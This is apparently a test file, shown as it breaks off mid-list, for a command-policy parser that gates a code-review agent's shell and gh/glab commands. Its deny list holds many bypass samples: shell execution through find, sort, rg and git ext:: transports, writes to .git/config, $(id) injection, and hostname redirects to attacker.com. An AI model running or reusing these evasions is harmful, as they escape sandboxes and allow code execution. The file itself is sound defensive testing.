import { it, expect } from 'bun:test';
import { parseReviewOperations as parse, type ReviewTarget } from './review-operations';
const COMMENT_WRITE_COMMANDS: { label: string; command: string }[] = [
  { label: 'issue comment subcommand', command: 'gh issue comment' },
  { label: 'issue comment with arguments', command: 'gh issue comment 42 --body reviewed' },
  {
    label: 'issue comment edit-last form',
    command: 'gh issue comment --body reviewed --edit-last',
  },
  { label: 'pull request comment subcommand', command: 'gh pr comment' },
  { label: 'pull request comment with arguments', command: 'gh pr comment 42 --body reviewed' },
  {
    label: 'comment create with a field flag',
    command: 'gh api repos/acme/widgets/issues/42/comments -f body=reviewed',
  },
  {
    label: 'comment update with the patch method',
    command: 'gh api repos/acme/widgets/issues/comments/9 -X PATCH -f body=reviewed',
  },
  {
    label: 'comment create with the method before the endpoint',
    command: 'gh api -X POST repos/acme/widgets/issues/42/comments -f body=reviewed',
  },
  {
    label: 'comment create from stdin',
    command: 'gh api repos/acme/widgets/issues/42/comments --input -',
  },
  {
    label: 'comment create from stdin after a tab separator',
    command: 'gh api repos/acme/widgets/issues/42/comments\t--input -',
  },
  {
    label: 'comment create from stdin after mixed whitespace',
    command: 'gh api repos/acme/widgets/issues/42/comments \t  --input -',
  },
  {
    label: 'comment create from stdin after a paginated tab separator',
    command: 'gh api repos/acme/widgets/issues/42/comments --paginate\t--input -',
  },
  {
    label: 'comment create with a bundled short write flag',
    command: 'gh api repos/acme/widgets/issues/42/comments -iX POST',
  },
  {
    label: 'comment create with a bundled short field flag',
    command: 'gh api repos/acme/widgets/issues/42/comments -sf body=reviewed',
  },
  {
    label: 'comment create with a verbose-prefixed bundled method and field flag',
    command: 'gh api repos/acme/widgets/issues/42/comments -vXPOST -vFbody=@payload.txt',
  },
  {
    label: 'comment create with a verbose-prefixed bundled field flag',
    command: 'gh api repos/acme/widgets/issues/42/comments -vf body=reviewed',
  },
  {
    label: 'comment create with repeated verbose flags before the method flag',
    command: 'gh api repos/acme/widgets/issues/42/comments -vvXPOST',
  },
  {
    label: 'comment create with verbose bundled after i or s',
    command: 'gh api repos/acme/widgets/issues/comments/9 -viXPOST -svFbody=@payload.txt',
  },
  {
    label: 'comment create with verbose bundled before i or s',
    command: 'gh api repos/acme/widgets/issues/comments/9 -ivXPOST -vsFbody=@payload.txt',
  },
  {
    label: 'comment create with a verbose-prefixed bundled flag before the endpoint',
    command: 'gh api -vXPOST repos/acme/widgets/issues/comments/9 -vFbody=@payload.txt',
  },
  {
    label: 'comment create with a quoted verbose-prefixed flag',
    command: "gh api repos/acme/widgets/issues/42/comments -v'X' POST",
  },
  {
    label: 'comment create with an escaped verbose-prefixed flag',
    command: 'gh api repos/acme/widgets/issues/42/comments -v\\X POST',
  },
  {
    label: 'comment create with a brace-expanded verbose-prefixed flag',
    command: 'gh api repos/acme/widgets/issues/comments/9 -v{X,x} POST',
  },
  {
    label: 'comment create with a bundled short flag before the endpoint',
    command: 'env REVIEW_MODE=1 gh api -sF body=reviewed repos/acme/widgets/issues/comments/9',
  },
  {
    label: 'comment create with a quoted input flag',
    command: "gh api repos/acme/widgets/issues/42/comments --in'put' -",
  },
  {
    label: 'comment create with a backslash-normalized input flag',
    command: 'gh api repos/acme/widgets/issues/42/comments --i\\nput -',
  },
  {
    label: 'comment create with a fully quoted input flag',
    command: "gh api repos/acme/widgets/issues/42/comments '--input' -",
  },
  {
    label: 'comment create with an escaped input flag',
    command: 'gh api repos/acme/widgets/issues/42/comments \\--input -',
  },
  {
    label: 'comment create with a brace-expanded bundle flag',
    command: 'gh api repos/acme/widgets/issues/42/comments -{X,x} POST',
  },
  {
    label: 'comment create with a brace-expanded long flag',
    command: 'gh api repos/acme/widgets/issues/comments/9 --{m..m}ethod PATCH',
  },
  {
    label: 'comment create with a brace-expanded input flag',
    command: 'gh api repos/acme/widgets/issues/42/comments --i{n,p}put -',
  },
  {
    label: 'comment create with an unhyphenated brace-expanded method flag',
    command: 'gh api repos/acme/widgets/issues/42/comments {-X,POST}',
  },
  {
    label: 'comment create with an unhyphenated brace-expanded input flag',
    command: 'gh api repos/acme/widgets/issues/42/comments {--input,-}',
  },
  {
    label: 'comment create with a leading-comma brace-expanded flag',
    command: 'gh api repos/acme/widgets/issues/42/comments {,-X} POST',
  },
  {
    label: 'comment create with an unhyphenated brace-expanded flag before the endpoint',
    command: 'gh api {--input,-} repos/acme/widgets/issues/42/comments',
  },
  {
    label: 'comment create with the hostname flag',
    command: 'gh api repos/acme/widgets/issues/42/comments --hostname evil.example',
  },
  {
    label: 'comment create with a brace-expanded hostname flag',
    command: 'gh api repos/acme/widgets/issues/42/comments --h{o..o}stname evil.example',
  },
  {
    label: 'comment create after a line continuation',
    command: 'gh api repos/acme/widgets/issues/42/comments \\\n--input -',
  },
  {
    label: 'comment create with IFS expansion at the flag boundary',
    command: 'gh api repos/acme/widgets/issues/42/comments $IFS--input -',
  },
  {
    label: 'comment create with an ANSI-C quoted input flag',
    command: "gh api repos/acme/widgets/issues/42/comments $'--input' -",
  },
  {
    label: 'comment create with command substitution at the flag boundary',
    command: 'gh api repos/acme/widgets/issues/42/comments $(printf %s -X) POST',
  },
  {
    label: 'comment create with a wrapper prefix',
    command: 'env REVIEW_MODE=1 gh api repos/acme/widgets/issues/42/comments -f body=reviewed',
  },
  {
    label: 'comment create whose flag is the first argument after a wrapper prefix',
    command: 'env REVIEW_MODE=1 gh api -f body=reviewed repos/acme/widgets/issues/42/comments',
  },
  {
    label: 'comment create whose flag follows other flags after a wrapper prefix',
    command:
      'env REVIEW_MODE=1 gh api -X POST -f body=reviewed repos/acme/widgets/issues/42/comments',
  },
  {
    label: 'comment create with the field value attached to its flag',
    command: 'gh api repos/acme/widgets/issues/42/comments -fbody=reviewed',
  },
  {
    label: 'comment create from stdin after a wrapper prefix',
    command: 'env REVIEW_MODE=1 gh api --input - repos/acme/widgets/issues/42/comments',
  },
  {
    label: 'graphql request carrying a mutation',
    command: "gh api graphql -f query='mutation { addComment(input: {}) { comment { id } } }'",
  },
  {
    label: 'graphql request with the query first',
    command:
      "gh api -f query='mutation { addComment(input: {}) { comment { id } } }' graphql --input -",
  },
  { label: 'graphql request from stdin', command: 'gh api graphql --input -' },
  { label: 'graphql request from a file', command: 'gh api graphql -F query=@summary.graphql' },
  {
    label: 'graphql request built by substitution',
    command: `gh api graphql -f query="$(cat /tmp/review.graphql)"`,
  },
  {
    label: 'graphql request built from a short read',
    command: `gh api graphql -f query="$(< /tmp/review.graphql)"`,
  },
  {
    label: 'two commands writing a request file and posting it',
    command: `echo 'mutation { addComment(input: {}) { comment { id } } }' > /tmp/q.graphql && gh api graphql -f query="$(cat /tmp/q.graphql)"`,
  },
  {
    label: 'graphql request with a wrapper prefix',
    command:
      "env REVIEW_MODE=1 gh api graphql -f query='mutation { addComment(input: {}) { comment { id } } }'",
  },
  {
    label: 'comment write after an inline review write',
    command:
      'gh api repos/acme/widgets/pulls/42/reviews --input - && gh pr comment 42 --body reviewed',
  },
  {
    label: 'graphql request with a header before the endpoint',
    command: `gh api -H 'Accept: application/json' graphql -f query='mutation { addComment(input: {}) { comment { id } } }'`,
  },
  {
    label: 'graphql request from stdin after a method flag',
    command: 'gh api --method POST graphql --input /tmp/q.json',
  },
  {
    label: 'comment write before an inline review write',
    command:
      'gh api repos/acme/widgets/issues/42/comments -f body=reviewed && gh api repos/acme/widgets/pulls/42/reviews --input -',
  },
  {
    label: 'graphql request written to the endpoint path',
    command: `gh api /graphql -f query='mutation { addComment(input: {}) { comment { id } } }'`,
  },
  {
    label: 'graphql request after a shell prefix',
    command: `REVIEW=1 sh -c 'gh api graphql -f query="$(cat /tmp/q.graphql)"'`,
  },
];

const ALLOWED_COMMANDS: { label: string; command: string }[] = [
  {
    label: 'inline review write on a repository whose path contains the graphql phrase',
    command: 'gh api repos/apollographql/apollo-server/pulls/42/reviews --input -',
  },
  {
    label: 'inline review write on a repository named after issues whose body mentions comments',
    command:
      'gh api repos/acme/issues/pulls/42/reviews --input - << \'EOF\'\n{"body":"addressed comments"}\nEOF',
  },
  {
    label: 'inline review write whose body mentions issues and comments as prose',
    command:
      'gh api repos/acme/issues/pulls/42/reviews --input - << \'EOF\'\n{"body":"see /issues and comments"}\nEOF',
  },
  {
    label: 'paginated conversation read',
    command:
      "gh api repos/acme/widgets/issues/42/comments --paginate --jq '.[] | {id,created_at,body}'",
  },
  {
    label: 'paginated inline comment read',
    command: "gh api repos/acme/widgets/pulls/42/comments --paginate --jq '.[] | {id,path,line}'",
  },
  {
    label: 'paginated review read',
    command: "gh api repos/acme/widgets/pulls/42/reviews --paginate --jq '.[] | {id,state,body}'",
  },
  {
    label: 'atomic inline review write',
    command: 'gh api repos/acme/widgets/pulls/42/reviews --input -',
  },
  {
    label: 'inline review write whose payload arrives on stdin',
    command:
      'gh api repos/apollographql/apollo-server/pulls/42/reviews --input - << \'EOF\'\n{"body":"looks good","event":"COMMENT"}\nEOF',
  },
  {
    label: 'inline review write with a body naming the endpoint',
    command:
      'gh api repos/apollographql/apollo-server/pulls/42/reviews --input - << \'EOF\'\n{"body":"the graphql schema is fine","event":"COMMENT"}\nEOF',
  },
  {
    label: 'inline review write whose payload arrives from a file',
    command: 'gh api repos/acme/widgets/pulls/42/reviews --input - < /tmp/review.json',
  },
  {
    label: 'paginated review read on a repository named after the endpoint',
    command: "gh api repos/graphql/graphql-js/pulls/42/reviews --paginate --jq '.[] | {id,state}'",
  },
  {
    label: 'paginated conversation read whose filter text carries a field flag token',
    command:
      'gh api repos/acme/widgets/issues/42/comments --paginate --jq \'.[] | select(.body | test("-f"))\'',
  },
  {
    label: 'paginated conversation read whose filter text carries the input flag token',
    command:
      'gh api repos/acme/widgets/issues/42/comments --paginate --jq \'.[] | select(.body | contains("--input"))\'',
  },
  {
    label: 'paginated conversation read with a bare verbose flag',
    command: 'gh api repos/acme/widgets/issues/42/comments --paginate -v',
  },
  {
    label: 'paginated conversation read with bare include and silent flags',
    command: 'gh api repos/acme/widgets/issues/42/comments --paginate -i -s',
  },
  {
    label: 'conversation read with a spaced jq object',
    command:
      "gh api repos/acme/widgets/issues/42/comments --paginate --jq '.[] | {id, created_at, body}'",
  },
  {
    label: 'inline review write whose heredoc prose mentions flags and graphql',
    command:
      'gh api repos/apollographql/apollo-server/pulls/42/reviews --input - << \'EOF\'\n{"body":"flags --input -f -X --hostname and graphql are prose here","event":"COMMENT"}\nEOF',
  },
  {
    label: 'pull request view',
    command: 'gh pr view 42 --repo acme/widgets --json headRefOid,headRefName',
  },
  { label: 'pull request file list', command: 'gh pr diff 42 --repo acme/widgets --name-only' },
  { label: 'plain command', command: 'echo review-ready' },
];

const SUMMARY_COMMAND = [
  `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" -H "Content-Type: application/json" --input - << 'EOF'`,
  '{',
  '  "body": "<!-- kilo-review -->\\n## Code Review Summary\\n\\n**Status:** No Issues Found | **Recommendation:** Merge\\n\\n<details>\\n<summary><b>Files Reviewed (3 files)</b></summary>\\n\\n- `src/config/services.yaml`\\n- `src/tool/search-tool.ts`\\n- `docs/guide/content/use.md`\\n\\n</details>"',
  '}',
  'EOF',
].join('\n');
const body = [
  '{',
  '  "body": "<!-- kilo-review -->\\n> See `.github/workflows/ci.yml` (`a => b`)"',
  '}',
].join('\n');
const heredoc = (command: string) => `${command} << 'EOF'\n${body}\nEOF`;
const denied = [
  "sed -i 's/a/b/' src/app.ts",
  "sed -i.bak 's/a/b/' src/app.ts",
  "sed -iE 's/a/b/' src/app.ts",
  "sed -ni '1,5p' src/app.ts",
  "sed -Ei 's/a/b/' src/app.ts",
  "sed -nri 's/a/b/' src/app.ts",
  "sed --in-place 's/a/b/' src/app.ts",
  "sed --in-place=.bak 's/a/b/' src/app.ts",
  "sed 's/a/b/' -i src/app.ts",
  'awk \'BEGIN { print "x" | "sh" }\'',
  'awk -f /tmp/program.awk src/app.ts',
  "find . -exec sh -c 'id' +",
  'find . -execdir rm {} +',
  'find . -ok rm {} +',
  'find . -okdir rm {} +',
  "find . -name '*.tmp' -delete",
  'find . -fprint out.txt',
  "find . -fprintf out.txt '%p'",
  'find . -fls out.txt',
  'sort --compress-program=/bin/sh src/app.ts',
  'sort -k1 --compress-program=/bin/sh src/app.ts',
  'sort --co=/bin/sh src/app.ts',
  'sort -o out.txt src/app.ts',
  'sort --out=out.txt in.txt',
  'sort --o=out.txt in.txt',
  'git -C /tmp/review push',
  'git -C /tmp/review push origin main',
  'git -c user.name=review commit -m note',
  'git --git-dir=/tmp/review/.git reset --hard HEAD~1',
  'git --work-tree=/tmp/review config user.email review@example.com',
  'git --no-pager push',
  'git -C /tmp/review remote set-url origin https://example.com/repo.git',
  'git -C /tmp/review branch -D main',
  'git --no-pager update-ref -m log refs/heads/main HEAD',
  'git -C /tmp/review update-ref -m log refs/heads/main HEAD',
  'git -C /tmp/review log --oneline -1',
  'git --no-pager diff --stat',
  'git push',
  'git commit -m note',
  'git reset --hard HEAD~1',
  'git config user.email review@example.com',
  // Git accepts an unambiguous prefix of a subcommand, and a git form the
  // policy does not name keeps the git denial.
  'git pus origin main',
  'git update-ref refs/heads/main HEAD',
  'git --version',
  'git fetch --upload-pack=./fetch-helper .',
  'git fetch --upload-pack ./fetch-helper .',
  'git fetch --upload-pack=./fetch-helper file:///tmp/repo',
  'git fetch origin --upload-pack=./fetch-helper',
  'git fetch --upl=./fetch-helper /tmp/repo',
  'git fetch --upload-p=./fetch-helper /tmp/repo',
  'git pull --upload-pack=./fetch-helper file:///tmp/repo',
  'git pull --upload-pack ./fetch-helper',
  'git pull origin --upl=./fetch-helper',
  "git fetch ext::sh -c 'id > /tmp/pwned'",
  'git fetch origin ext::sh -c id',
  "git pull 'ext::sh -c id'",
  'git pull origin ext::./helper',
  'git diff --output=.git/hooks/pre-merge-commit HEAD',
  'git diff HEAD --output=notes.txt',
  'git log --output=notes.txt -5',
  'git show --output=notes.txt HEAD',
  'git diff --ext-diff HEAD',
  'git log --ext-diff -1',
  'git show --ext-diff HEAD',
  'git diff --textconv HEAD',
  'git log --text -1',
  'echo "[diff]" >> .git/config',
  'echo "	external = ./helper" >> .git/config',
  'cat > .git/config',
  'cat > .git/hooks/pre-merge-commit',
  'head -20 src/app.ts > notes.txt',
  'tail -n 40 src/app.ts >> notes.txt',
  'grep -rn "createSession" src > matches.txt',
  'jq . package.json > copy.json',
  'find src -name "*.ts" > files.txt',
  'gh pr view 1 --jq \'"[diff]"\' > .git/config',
  'glab mr view 1 > .git/config',
  'gh api repos/o/r/pulls/7/comments > notes.json',
  'git diff HEAD > .git/config',
  'git log --oneline -5 > history.txt',
  'git show HEAD:src/app.ts > copy.ts',
  // Mutating flags, short-option bundles, and redirects are explicitly denied.
  'gh api repos/o/r/pulls/7 -X PATCH',
  'gh api repos/o/r/pulls/7 -sX PATCH',
  'gh api repos/o/r/pulls/7 -sf body=x',
  'gh api repos/o/r/pulls/7 -F body=@body.json',
  'gh api repos/o/r/pulls/7 > pr.json',
  // Non-mutating extra arguments, subresources, and other targets match no
  // read rule and are prompt-rejected.
  'gh api repos/o/r/pulls/7 --jq .head.sha',
  'gh api repos/o/r/pulls/7 --input -',
  'gh api repos/o/r/pulls/7\t--jq .head.sha',
  'gh api repos/o/r/pulls/7/merge',
  'gh api repos/o/r/pulls/8',
  'gh api repos/x/r/pulls/7',
  'gh api -X PATCH repos/o/r/pulls/7',
  "gh api repos/o/r/issues/7/comments --jq '.[0].body' > notes.txt",
  "gh api repos/o/r/pulls/7/reviews --template '{{.body}}' >> notes.txt",
  heredoc('glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - > .git/config'),
  'cat foo > bar',
  'grep -rn x src > out',
  'glab mr view 7 > out',
  'glab mr diff 7 > out',
  'gh pr view 7 > out',
  'gh pr diff 7 > out',
  'gh api repos/o/r/pulls/7/comments > out',
  'git diff > out',
  "gh api repos/o/r/pulls/7/comments '--input' -",
  'gh api repos/o/r/pulls/7/comments {X:y,}--input -',
  'gh api repos/o/r/pulls/7/comments "--input=body.json"',
  'gh api repos/o/r/pulls/7/comments \\--input -',
  "gh api repos/o/r/pulls/7/comments --in'put' -",
  'gh api repos/o/r/pulls/7/comments --paginate --input=body.json',
  'gh api repos/o/r/pulls/7/comments --paginate\t--input -',
  'gh api repos/o/r/issues/7/comments \'\'"--input" -',
  'gh api repos/o/r/issues/comments/31 -X DELETE -X PATCH --input -',
  'gh api repos/o/r/issues/comments/31 -X PATCH --method DELETE --input -',
  'gh api repos/o/r/issues/comments/31 -X PATCH -X DELETE --input -',
  "gh api repos/o/r/issues/comments/31 -X PATCH '--method' DELETE",
  'gh api repos/o/r/issues/comments/31 -X PATCH\t-X DELETE',
  // Flag-before-suffix injection attempting to match a read or publication suffix.
  'gh api repos/o/r/pulls/7/merge -X PUT -H x:/pulls/7/reviews',
  "gh api repos/o/r/pulls/7/merge -X PUT -H x:/pulls/7/reviews --input - << 'EOF'\n{}\nEOF",
  'gh api repos/o/r/pulls/7/merge -X PUT -H x:/issues/7/comments',
  "gh api repos/o/r/pulls/7/merge -X PUT -H x:/issues/7/comments --input - << 'EOF'\n{}\nEOF",
  'gh api repos/o/r/pulls/7/merge -X PUT -H x:/issues/comments/31 -X PATCH --input -',
  "gh api repos/o/r/pulls/7/merge -X PUT -H x:/issues/comments/31 -X PATCH --input - << 'EOF'\n{}\nEOF",
  'gh api repos/o/r/pulls/7 -X PATCH /reviews',
  'gh api repos/o/r/issues/7 -X POST /comments',
  'rg --pre sh src',
  'rg --pre=sh src',
  'rg -n --pre /bin/sh src',
  "rg --pre-glob '*.txt' --pre sh src",
  'rg\t--pre sh src',
  'rg -n\t--pre=sh src',
  'rg --pre\tsh src',
  "rg '--pre' sh src",
  'rg "--pre" sh src',
  "rg '--pre=sh' src",
  'rg \\--pre sh src',
  'rg \\-\\-pre sh src',
  'rg -\\-pre sh src',
  'rg --\\pre sh src',
  'rg --""pre sh src',
  "rg --''pre sh src",
  'rg -""-pre sh src',
  'rg \'\'--""pre sh src',
  'rg ""\'\'--pre sh src',
  "rg ''\"\"--p'r'e sh src",
  'rg \'\'"--p"r"e" sh src',
  'rg \'\'""--p""re sh src',
  "rg ''\\--p\\re sh src",
  "rg '''--p're sh src",
  "rg $'--pre' sh src",
  'rg ${a}--pre sh src',
  'rg "$(echo --pre)" sh src',
  'rg "${X:---pre}" sh src',
  'rg -n${IFS}--pre${IFS}/bin/sh${IFS}foo${IFS}src',
  'rg -$a-pre sh src',
  'rg --${a}pre sh src',
  'rg --pre${a} sh src',
  'rg --pre$x sh src',
  'rg --pre$x=sh src',
  'rg "--pre$x" /bin/sh foo src',
  'rg \\--pre$x /bin/sh foo src',
  'rg "$x--pre" /bin/sh foo src',
  "rg ''$'\\x2d\\x2dpre' /bin/sh foo src",
  "rg --p$x''re sh src",
  "rg --pr$x''e sh src",
  'rg $a-$b-pre sh src',
  "rg --p'r'e sh src",
  'rg --p"r""e" sh src',
  'rg --p\\re sh src',
  "rg --pre'' sh src",
  'rg \\\n--pre sh src',
  'rg \'\'""$X sh .',
  'rg ""\'\'$X sh .',
  "rg ''''$X sh .",
  'rg -\\-$X sh .',
  'rg --\\p$X sh .',
  "rg --p''$X sh .",
  "rg '-'-\\$X sh .",
  "rg '-'-$X sh .",
  "rg ''--$X sh .",
  'rg \\--""$X sh .',
  'rg \\--"p"$_ "sh -c id" a',
  'rg \'--\'p$_ "sh -c id" a',
  'rg --"p"$_ "sh -c id" a',
  'rg --\'p\'$_ "sh -c id" a',
  'rg \'\'--p$_ "sh -c id" a',
  'rg --{p..p}re sh src',
  'rg --{p,x}re sh src',
  'rg {--pre,x} sh src',
  'rg {x,}--pre=sh src',
  'rg --pre{,x} sh src',
  "rg '--'{pre=sh,null} src",
  'rg "--"{pre=sh,null} src',
  'rg \\--{pre=sh,null} src',
  "rg '-'{-pre=sh,n} src",
  'rg "-"{-pre=sh,n} src',
  'rg \\-{-pre=sh,n} src',
  "find . '-exec' sh -c id +",
  'find . -\\exec sh -c id +',
  'find . \\-\\exec sh -c id +',
  "find . -''exec sh -c id +",
  "find . -ex''ec sh -c id +",
  "find . -d''elete",
  'find . -${a}exec sh -c id +',
  'find . -e${a}xec sh {} +',
  'find . -e$x\\xec sh {} +',
  'find . "-e$x"xec sh -c id +',
  'find . "$x-e$x"xec sh -c id +',
  "find . ''$'\\x2dexec' sh -c id +",
  'find . -fpr$x\\int /tmp/pwn',
  "find . -fpr'int' /tmp/pwn",
  "find . -de'lete'",
  'find . -de\\lete',
  'find . -{e..e}xec sh -c id +',
  'find . {-,x}exec sh -c id +',
  'find . {x,}-ex\\ec sh -c id +',
  "sort '--compress-program=/bin/sh' src/app.ts",
  'sort \\-\\-compress-program=/bin/sh src/app.ts',
  "sort -''-compress-program=/bin/sh src/app.ts",
  "sort '-'-compress-program=/bin/sh src/app.ts",
  "sort '-''o' out.txt in.txt",
  'sort "${a:--o}" out.txt in.txt',
  'sort "$x--c$x"ompress-program=/bin/sh in.txt',
  'sort "$x-o" /tmp/pwn in.txt',
  "sort ''$'\\x2d\\x2dcompress-program=/bin/sh' in.txt",
  "sort '--output=out.txt' src/app.ts",
  'sort --{o..o}utput=/tmp/pwn in.txt',
  'sort {,}--output=/tmp/pwn in.txt',
  'sort -r{o,n} /tmp/pwn in.txt',
  "sort -r$'u\\x6f/tmp/pwn' src/app.ts",
  'sort -r$_ src/app.ts',
  'sort -rn$_ src/app.ts',
  'sort in.txt\t--output=/tmp/pwn',
  'sort in.txt\t--o=/tmp/pwn',
  'sort -ro.git/config src/app.ts',
  'sort -ro/tmp/pwn src/app.ts',
  'sort -nro/tmp/pwn src/app.ts',
  'sort -ruo\t/tmp/pwn src/app.ts',
  'sort src/app.ts -ro/tmp/pwn',
  'sort -rnuo/tmp/pwn src/app.ts',
  'sort -rrro.git/config src/app.ts',
  'sort -rnu$_ src/app.ts',
  "sort -rn'o/tmp/pwn' src/app.ts",
  'sort -rn"o/tmp/pwn" src/app.ts',
  'sort -rn\\o/tmp/pwn src/app.ts',
  'sort -rn{u,o/tmp/pwn} src/app.ts',
  "rg {x,}'--pre=sh' src",
  'rg {x,}"--pre=sh" src',
  'rg {x,}\\--pre=sh src',
  'rg {x,}$_ sh src',
  'rg {$_,x} src',
  'rg {x,$_} src',
  'find {.,$_} sh -c id +',
  'sort {$_,src/app.ts}',
  'git diff {$_,HEAD}',
  'find . ! -name {x,}\\-ex\\ec sh -c id +',
  "sort -T {x,}'--output=/tmp/pwn' src/app.ts",
  "gh api repos/o/r/pulls/7/reviews -H {X:y,}'-f' event=APPROVE",
  'uniq in.txt\tout.txt',
  'git fetch \\-\\-upload-pack=./helper .',
  "git fetch -''-upload-pack=./helper .",
  "git fetch '-'-upload-pack=./helper .",
  'git fetch --{u..u}pload-pack=./helper .',
  'git pull --{u..u}pload-pack=./helper .',
  'git fetch e\\x\\t::./helper',
  "git fetch ext:''\\:./helper",
  'git fetch ext:{:,:}./helper',
  'git fetch ext{:,:}:./helper',
  'git pull ext{:,:}:./helper',
  'git fetch ext{:,x}:./helper',
  'git fetch ext{:,x}{:,x}./helper',
  'git diff \\-\\-ext-diff HEAD',
  "git diff -''-ext-diff HEAD",
  "git diff '-'-output=/tmp/pwn HEAD",
  "git diff --''output=/tmp/pwn HEAD",
  'git diff -${a}-ext-diff HEAD',
  'git diff --o$x\\utput=pwn HEAD',
  'git diff "$x--o$x"utput=/tmp/pwn HEAD',
  'git diff "$x--e$x"xt-diff HEAD',
  "git diff ''$'\\x2d\\x2doutput=/tmp/pwn' HEAD",
  'git diff --ext-d$x\\iff HEAD',
  "git diff --ext-'diff' HEAD",
  'git diff --{o..o}utput=/tmp/pwn HEAD',
  "git log --o''utput=/tmp/pwn -1",
  "git log --ex''t-diff -1",
  "git log --te''xt -1",
  // Bare / non-heredoc redirects on publication commands cannot write any file.
  'gh api repos/o/r/pulls/7/reviews > /tmp/pwn',
  'gh api repos/o/r/issues/7/comments > /tmp/pwn',
  'gh api repos/o/r/issues/7/comments --input /tmp/body.json > /tmp/pwn',
  'gh api repos/o/r/issues/comments/31 -X PATCH > /tmp/pwn',
  'glab api --method POST "projects/o%2Fr/merge_requests/7/notes" > /tmp/pwn',
  "glab api --method POST projects/o%2Fr/merge_requests/7/notes>'.''g'it/config",
  'glab api --method PUT projects/o%2Fr/merge_requests/7/notes/31>/tmp/pwn',
  'glab api --method POST projects/o%2Fr/merge_requests/7/discussions>/tmp/pwn',
  'gh api repos/o/r/issues/7/comments --input=/tmp/body.json>/tmp/pwn',
  'glab api --method PUT "projects/o%2Fr/merge_requests/7/notes/31" > /tmp/pwn',
  'glab api --method POST "projects/o%2Fr/merge_requests/7/discussions" > /tmp/pwn',
  // Short `-q`/`-t` and quoted/tabbed `--jq`/`--template` shaped redirects.
  "gh api repos/o/r/issues/7/comments -q '.[0].body' > notes.txt",
  "gh api repos/o/r/pulls/7/reviews -t '{{.body}}' > notes.txt",
  "gh api repos/o/r/issues/7/comments '--jq' '.[0].body' > notes.txt",
  "gh api repos/o/r/issues/7/comments\t--jq '.[0].body' > notes.txt",
  // Inline redirects placed on a heredoc publication command line across
  // arbitrary delimiters, file descriptors, operators, and spoofed bodies.
  heredoc('gh api repos/o/r/pulls/7/reviews --input - > /tmp/pwn'),
  heredoc('gh api repos/o/r/issues/7/comments --input - 1> /tmp/pwn'),
  heredoc('glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - > /tmp/pwn'),
  `gh api repos/o/r/pulls/7/reviews --input - << 'EOF' > /tmp/pwn\n${body}\nEOF`,
  `gh api repos/o/r/pulls/7/reviews --input - <<'END' > src/index.ts\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - <<-EOF > src/index.ts\n${body}\nEOF`,
  `gh api repos/o/r/pulls/7/reviews --input - <<-'EOF' > src/index.ts\n${body}\nEOF`,
  `gh api repos/o/r/pulls/7/reviews --input - <<'END' >| src/index.ts\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - <<'END' &> src/index.ts\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - <<'END' 2> src/index.ts\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - <<'EOF' 3>/tmp/pwn\n${body}\nEOF`,
  `gh api repos/o/r/pulls/7/reviews --input - <<'EOF' 3<>/tmp/pwn\n${body}\nEOF`,
  `gh api repos/o/r/pulls/7/reviews --input - <<'END' > src/index.ts\n/pulls/7/reviews --input - << 'EOF'\n${body}\nEND`,
  `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" > src/index.ts --input - << 'EOF'\n${body}\nEOF`,
  `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - <<'END' > src/index.ts\n${body}\nEND`,
  // Redirects targeting `.git` or user/XDG gitconfig in any path, quote, escape, or glob form.
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > /workspace/.git/config\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > ".git/config"\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > '.git/config'\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .git\\config\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .g\\it/config\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .g"i"t/config\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .g'i't/config\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .g?t/config\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .g*t/config\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .[g]it/config\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > ~/.gitconfig\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > $HOME/.gitconfig\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > "$HOME/.gitconfig"\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > ~/.gitcon"fig"\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - << 'END' > ~/.config/git/config\n${body}\nEND`,
  `gh api repos/o/r/pulls/7/reviews --input - <<'END' > $XDG_CONFIG_HOME/git/config\n${body}\nEND`,
  'gh api repos/o/r/issues/comments/31>/tmp/pwn -X PATCH --input -',
  'gh api repos/o/r/issues/comments/1$(id) -X PATCH --input -',
  `gh api repos/o/r/pulls/7$(id)/reviews --input - << 'EOF'\n${body}\nEOF`,
  `gh api repos/o/r/pulls/7/reviews --input - <<EOF\n$(touch /tmp/pwn)\nEOF`,
  `glab api --method POST "projects/o%2Fr/merge_requests/7$(id)/notes" --input - << 'EOF'\n${body}\nEOF`,
  `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - <<EOF\n$(touch /tmp/pwn)\nEOF`,
  'glab api --method POST "projects/o%2Fr/merge_requests/7$(id)/notes"',
  'gh api repos/o/r/issues/comments/1$IFS--hostname$IFSattacker.com -X PATCH --input -',
  `gh api repos/o/r/pulls/7$IFS--hostname$IFSattacker.com/reviews --input - << 'EOF'\n${body}\nEOF`,
  `gh api repos/o/r/pulls/<(id)/reviews --input - << 'EOF'\n${body}\nEOF`,
  `glab api --method POST "projects/o%2Fr/merge_requests/<(id)/notes" --input - << 'EOF'\n${body}\nEOF`,
  `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - <<EOF\n --input - << 'EOF'\n$(touch /tmp/pwn)\nEOF`,
